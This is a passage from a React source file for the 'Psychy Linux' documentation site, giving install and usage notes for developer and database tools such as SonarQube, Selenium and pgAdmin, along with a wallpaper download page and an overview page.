                        <p><strong>Description:</strong> SonarQube is an automated code review and static analysis tool that detects bugs, vulnerabilities, and code smells in 30+ programming languages.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.sonarsource.com/products/sonarqube/">https://www.sonarsource.com/products/sonarqube/</a><br />
                            <strong>Install / source (Debian):</strong><br />
                            # Install Java (required) <br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install -y openjdk-17-jdk</code><br />
                            # Download SonarQube <br />
                            <code>wget <br />
                                https://binaries.sonarsource.com/Distribution/sonarqube/sonarqube-10.2.0.74804.zip</code><br />
                            <code>unzip sonarqube-10.2.0.74804.zip</code><br />
                            <code>sudo mv sonarqube-10.2.0.74804 /opt/sonarqube</code><br />

                            # Start SonarQube <br />
                            <code>cd /opt/sonarqube/bin/linux-x86-64</code><br />
                            <code>./sonar.sh start</code><br />
                            # Stop SonarQube <br />
                            <code>./sonar.sh stop</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Start server: <code>/opt/sonarqube/bin/linux-x86-64/sonar.sh start</code><br />
                            Access UI: <a href='http://localhost:9000'>http://localhost:9000</a> (default login: admin/admin) <br />
                            Run analysis: <code>sonar-scanner -D sonar.login=your_token_here</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Application directory: <code>/opt/sonarqube/</code><br />
                            Configuration  <code>/opt/sonarqube/conf/sonar.properties</code><br />
                            Service file: <code>/etc/systemd/system/sonar.service</code></p>

                        <h3>Postman</h3>
                        <p><strong>Description:</strong> Postman is an API platform for testing, designing, and managing APIs with a user-friendly GUI.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.postman.com/">https://www.postman.com/</a><br />
                            <strong>Install / source (Debian):</strong><br />

                            # Install via Snap    <br />
                            <code>sudo snap install postman</code>  <br />
                            # Or manual install  <br />
                            # Extract tarball to /opt/Postman/  <br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Launch the app or use the web version<br />
                            Send API requests and inspect responses<br />
                            Automate tests in the Tests tab<br />
                            Run collections and switch environments<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Snap installation: <code>/snap/postman/</code><br />
                            Configuration: <code>~/.config/Postman/</code><br />
                            Desktop entry: <code>/usr/share/applications/postman.desktop</code></p>

                        <h3>JUnit</h3>
                        <p><strong>Description:</strong> JUnit is a unit testing framework for Java that enables repeatable automated tests for individual code units. <br />
                            <strong>Official / project URL:</strong> <a href="https://junit.org/">https://junit.org/</a><br />
                            <strong>Install / source (Debian):</strong><br />
                            <code>sudo apt install junit</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            APT package: <code>junit</code><br />
                            Maven local repository: <code>~/.m2/repository</code><br />
                            Gradle cache: <code>~/.gradle/caches</code></p>

                        <h3>Selenium</h3>
                        <p><strong>Description:</strong> Selenium is an open-source framework for automating web browsers, enabling functional and regression testing via WebDriver and Selenium Grid.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.selenium.dev/">https://www.selenium.dev/</a><br />
                            <strong>Install / source (Python):</strong><br />
                            # Python bindings <br />
                            <code>pip install selenium</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            WebDriver API: navigate URLs, click elements, enter text <br />
                            Element location: <code>By.id(), By.cssSelector(), By.xpath()</code> <br />
                            <strong>Python Example:</strong><br />
                            <code>from selenium import webdriver</code><br />
                            <code>from selenium.webdriver.common.by import By</code><br />
                            <code>driver = webdriver.Firefox()</code><br />
                            <code>driver.get("https://www.example.com")</code><br />
                            <code>element = driver.find_element(By.LINK_TEXT, "More information...")</code><br />
                            <code>element.click()</code><br />
                            <code>driver.quit()</code><br />
                            Selenium grid: <code>java -jar selenium-server-standalone-x.x.x.jar</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Python bindings: <code>/usr/lib/python3/dist-packages/selenium</code><br />
                            Browser drivers: <code>/usr/local/bin</code> or system PATH</p>
                    </div>
                    <div className="doc-section">
                        <h2>Database GUIs / Admin Tools</h2>

                        <h3>phpMyAdmin</h3>
                        <p><strong>Description:</strong> phpMyAdmin is a free, web-based tool for managing MySQL or MariaDB databases.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.phpmyadmin.net/">https://www.phpmyadmin.net/</a><br />
                            <strong>Install / source (Debian):</strong><br />
                            <code>sudo apt install phpmyadmin</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Web Access: <a href='http://localhost/phpmyadmin'>http://localhost/phpmyadmin</a> or domain cPanel<br />
                            CRUD operations on databases, tables, records<br />
                            SQL editor: SQL tab<br />
                            Import/Export: SQL, CSV, XML formats<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Configuration: <code>/etc/phpmyadmin/</code><br />
                            Web Files: <code>/usr/share/phpmyadmin/</code> or <code> /var/www/html/phpmyadmin </code></p>

                        <h3>DBeaver</h3>
                        <p><strong>Description:</strong> DBeaver is a universal, open-source database tool supporting any database with a JDBC driver.<br />
                            <strong>Official / project URL:</strong> <a href="https://dbeaver.io/">https://dbeaver.io/</a><br />
                            <strong>Install / source (Debian):</strong><br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install -y dbeaver-ce</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Connect to database via GUI<br />
                            Execute SQL queries with syntax highlighting<br />
                            Browse / edit tables, schemas, views<br />
                            Command-line: <code>dbeaver -f "path/to/script.sql" -con "name=my-db-connection"</code><br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Executable: /usr/bin/dbeaver<br />
                            Configuration / workspace: ~/.local/share/DBeaverData/</p>

                        <h3>pgAdmin</h3>
                        <p><strong>Description:</strong> pgAdmin is a GUI tool for managing PostgreSQL databases.<br />
                            <strong>Official / project URL:</strong> <a href="https://www.pgadmin.org/">https://www.pgadmin.org/</a><br />
                            <strong>Install / source (Debian):</strong><br />
                            <code>sudo apt update</code><br />
                            <code>sudo apt install -y pgadmin4</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Connect to server: host, port, username, password<br />
                            Query Tool: execute SQL commands<br />
                            Backup / Restore: GUI or pg_dump / pg_restore<br />
                            Object Explorer: navigate databases, schemas, tables<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Configuration:<code> ~/.pgadmin/ </code><br />
                            Executable: <code> /usr/bin/pgadmin4 </code><br />
                            Log file: <code> ~/.pgadmin/pgadmin4.log </code></p>

                        <h3>Mongo Express</h3>
                        <p><strong>Description:</strong> Mongo Express is a lightweight, web-based administrative interface for MongoDB, built with Node.js.<br />
                            <strong>Official / project URL:</strong> <a href="https://github.com/mongo-express/mongo-express">https://github.com/mongo-express/mongo-express</a><br />
                            <strong>Install / source (Debian):</strong><br />
                            # Install Node.js: <br />
                            <code>sudo apt install -y nodejs npm</code><br />
                            # Install mongo-express globally: <br />
                            <code>sudo npm install -g mongo-express</code><br />
                            # Start mongo-express: <br />
                            <code>mongo-express</code><br />
                            <strong>Common usage / commands / examples:</strong><br />
                            Start server: <code>mongo-express</code><br />
                            Configure connection via environment variables (e.g., <code>ME_CONFIG_MONGODB_SERVER</code>) or config files<br />
                            Access UI: <a href='http://localhost:8081'>http://localhost:8081</a><br />
                            GUI operations: CRUD, manage databases / collections, GridFS files<br />
                            <strong>Typical location (Debian / package / installer):</strong><br />
                            Global npm install: executable → <code>/usr/local/bin/mongo-express,</code> source → <code>/usr/local/lib/node_modules/mongo-express/</code><br />
                            Local npm install: executable → <code>node_modules/.bin/mongo-express       </code><br />
                        </p>
                    </div>
                </div >
            );
        } else if (path.includes('/wallpapers')) {
            return (
                <div className="page-content-main">

                    <h1>Wallpapers</h1>
                    <p className="intro">Download official Psychy Linux wallpapers for your desktop.</p>

                    <div className="wallpaper-grid">
                        <div className="wallpaper-card">
                            <div className="wallpaper-preview">
                                <img src={psychy1} alt="psychy1" />
                            </div>
                            <h3>Demon Blood Art</h3>
                            {/* <p>Resolution: 3840x2160</p> */}
                            <button className="download-btn" onClick={() => handleDownload(psychy1, 'demon-blood-art.png')}>Download</button>
                        </div>

                        <div className="wallpaper-card">
                            <div className="wallpaper-preview">
                                <img src={psychy2} alt="psychy2" />
                            </div>
                            <h3>Eclipse</h3>
                            {/* <p>Resolution: 3840x2160</p> */}
                            <button className="download-btn" onClick={() => handleDownload(psychy2, 'eclipse.png')}>Download</button>
                        </div>

                        <div className="wallpaper-card">
                            <div className="wallpaper-preview">
                                <img src={psychy3} alt="psychy3" />
                            </div>
                            <h3>Abstract </h3>
                            {/* <p>Resolution: 2560x1440</p> */}
                            <button className="download-btn" onClick={() => handleDownload(psychy3, 'abstract.png')}>Download</button>
                        </div>

                        <div className="wallpaper-card">
                            <div className="wallpaper-preview">
                                <img src={psychy4} alt="psychy4" />
                            </div>
                            <h3>Razing Fire</h3>
                            {/* <p>Resolution: 1920x1080</p> */}
                            <button className="download-btn" onClick={() => handleDownload(psychy4, 'razing-fire.png')}>Download</button>
                        </div>

                        <div className="wallpaper-card">
                            <div className="wallpaper-preview">
                                <img src={psychy5} alt="psychy5" />
                            </div>
                            <h3>Degle</h3>
                            {/* <p>Resolution: 3840x2160</p> */}
                            <button className="download-btn" onClick={() => handleDownload(psychy5, 'degle.png')}>Download</button>
                        </div>

                    </div>

                    {/* <div className="content-section">
                        <h2>Community Wallpapers</h2>
                        <p>Check out wallpapers created by our community members. Submit your own creations to be featured here!</p>
                    </div> */}
                </div>
            );

        } else {
            return (
                <div className="doc-content">
                    <h1>Documentation</h1>
                    <p className="intro">Welcome to the Psychy Linux Documentation. Select a section from the navigation menu to get started.</p>

                    <div className="doc-overview">
                        <div className="overview-card">
                            <h2>📄 Documentation Pages</h2>
                            <p>Comprehensive guides covering installation, configuration, and usage of Psychy Linux.</p>
                        </div>

                        <div className="overview-card">
                            <h2>🛠️ Tools Documentation</h2>
                            <p>Detailed documentation for all penetration testing tools included in Psychy Linux.</p>
                        </div>

                        <div className="overview-card">
                            <h2>🖼️ Wallpapers</h2>
                            <p>Download official and community-created wallpapers for your desktop.</p>
                        </div>
                    </div>
                </div>
            );
        }
    };

    return (
        <div className="documentation-page">
            <Navigation />
            <div className="doc-container">
                {renderContent()}
            </div>
        </div>
    );
};

export default Documentation;
